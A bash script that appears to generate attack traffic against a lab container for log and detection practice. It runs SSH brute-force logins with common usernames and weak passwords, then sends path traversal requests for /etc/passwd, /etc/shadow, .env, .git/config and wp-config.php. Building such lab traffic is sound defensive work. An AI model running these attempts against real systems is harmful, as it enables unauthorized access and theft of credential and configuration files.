#!/bin/bash
# Lab attacker: generates SSH brute force + path traversal traffic against the
# target container. LAB ONLY. Re-run with: docker compose run --rm attacker
set -u

TARGET="${TARGET:-target}"
USERS="root admin postgres oracle"
PASSWORDS="*** letmein password 123456 qwerty"

# Wait for sshd to accept connections (target may still be booting).
echo "[lab] waiting for ${TARGET}:22 ..."
for _ in $(seq 1 60); do
  if timeout 1 bash -c "</dev/tcp/${TARGET}/22" 2>/dev/null; then
    break
  fi
  sleep 1
done

echo "[lab] ssh brute force against ${TARGET}"
for user in $USERS; do
  for pass in $PASSWORDS; do
    sshpass -p "$pass" ssh \
      -o StrictHostKeyChecking=no \
      -o UserKnownHostsFile=/dev/null \
      -o ConnectTimeout=5 \
      -o NumberOfPasswordPrompts=1 \
      "${user}@${TARGET}" exit 2>/dev/null || true
  done
done

echo "[lab] path traversal requests"
for path in \
  "/../../etc/passwd" \
  "/%2e%2e%2f%2e%2e%2fetc/shadow" \
  "/.env" \
  "/.git/config" \
  "/wp-config.php" \
  "/../../etc/group"; do
  curl -s --path-as-is -o /dev/null "http://${TARGET}${path}" || true
done

echo "[lab] replay complete. Inspect target logs with:"
echo "      docker compose exec target tail -n 40 /var/log/auth.log"
echo "      docker compose exec target tail -n 20 /var/log/nginx/access.log"